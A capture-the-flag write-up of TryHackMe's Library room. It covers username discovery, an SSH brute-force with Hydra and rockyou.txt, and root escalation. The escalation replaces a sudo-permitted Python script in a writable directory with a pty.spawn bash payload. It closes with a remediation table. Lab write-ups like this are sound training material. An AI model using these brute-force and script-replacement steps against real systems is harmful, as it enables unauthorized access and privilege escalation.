# TryHackMe — Library

**Platform:** TryHackMe
**Difficulty:** Easy
**OS:** Linux (Ubuntu)
**Skills:** Username enumeration via web content, `robots.txt` wordlist hinting, SSH brute-forcing (Hydra), sudo rule abuse via file replacement (directory write permission bypassing file read-only protection)

> This writeup redacts the user flag value and keeps the technique generic for root, consistent with the rest of this collection's redaction approach.

## Summary

Library is an easy-rated boot-to-root originally built for the BSides Guatemala CTF. The room is deliberately light on technical complexity and heavy on enumeration: a blog post reveals a username, and `robots.txt` all but names the wordlist to brute-force the corresponding SSH password with. Privilege escalation hinges on a sudo rule permitting any Python interpreter to run a specific script — one that's read-only to the compromised user, but sitting in a directory they can still write to, allowing it to be deleted and replaced outright.

## Enumeration

### Nmap

```
22/tcp open  ssh
80/tcp open  http
```

### Web Content — Username Disclosure

Browsing the site revealed a blog-style post, authored by (or otherwise associated with) the username **`meliodas`**.

### `robots.txt` — Wordlist Hint

```
User-agent: rockyou
Disallow: /
```

This non-standard `robots.txt` entry is a deliberate, tongue-in-cheek hint from the room's author: the user-agent field doesn't correspond to any real crawler — it's naming the **`rockyou.txt`** wordlist to use for the next step.

## Initial Access

### SSH Brute-Forcing

```bash
hydra -l meliodas -P /usr/share/wordlists/rockyou.txt ssh://<target-ip> -t 4
```

```
[22][ssh] host: <target-ip>   login: meliodas   password: iloveyou1
```

### SSH Access

```bash
ssh meliodas@<target-ip>
```

This provided a shell as **`meliodas`**, and `user.txt` was retrieved from the home directory, alongside a file named `bak.py`.

## Privilege Escalation

Checking sudo permissions:

```bash
sudo -l
```

```
(ALL) NOPASSWD: /usr/bin/python* /home/meliodas/bak.py
```

This permits running **any** Python interpreter (the wildcard matches `python`, `python3`, etc.) against the specific script `/home/meliodas/bak.py`, as root, with no password. Examining the file's permissions showed it was owned by root and **read-only** for `meliodas` — directly editing it wasn't possible.

### Bypassing the Read-Only Protection

Critically, while the **file** itself was read-only, the **directory** containing it (`meliodas`'s own home directory) was still writable by `meliodas`. On Linux, deleting a file is governed by the permissions of its *containing directory*, not the file itself — so the read-only script could simply be deleted and replaced with a new file of the same name:

```bash
rm bak.py
cat > bak.py << 'EOF'
import pty
pty.spawn("/bin/bash")
EOF
```

### Exploitation

```bash
sudo python3 /home/meliodas/bak.py
```

Since the sudo rule matches on the file path (and permits any Python version), running it against the now-attacker-controlled script executed the replacement code with root's privileges, spawning a root shell.

`root.txt` was retrieved from `/root`, confirming full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Username disclosed via public blog content | A blog post revealed a valid system username | Avoid using real system usernames as public-facing author names |
| Weak SSH password | `meliodas`'s password was present in `rockyou.txt`, a famously common wordlist | Enforce strong, unique passwords; apply account lockout/rate limiting on SSH |
| Sudo rule on a file-permission-protected but directory-writable script | Read-only file permissions were ineffective protection since the containing directory remained writable, allowing delete-and-replace | Never rely solely on file permissions to protect a script referenced by a sudo rule; ensure the entire directory chain is not writable by the permitted user, or better, avoid granting sudo on any interpreter + user-reachable-path combination entirely |

## Tools Used

- `nmap` — port/service scanning
- Web browser — username/wordlist-hint discovery
- Hydra — SSH password brute-forcing
- `ssh` — remote access
- File replacement via directory write permissions — privilege escalation to root
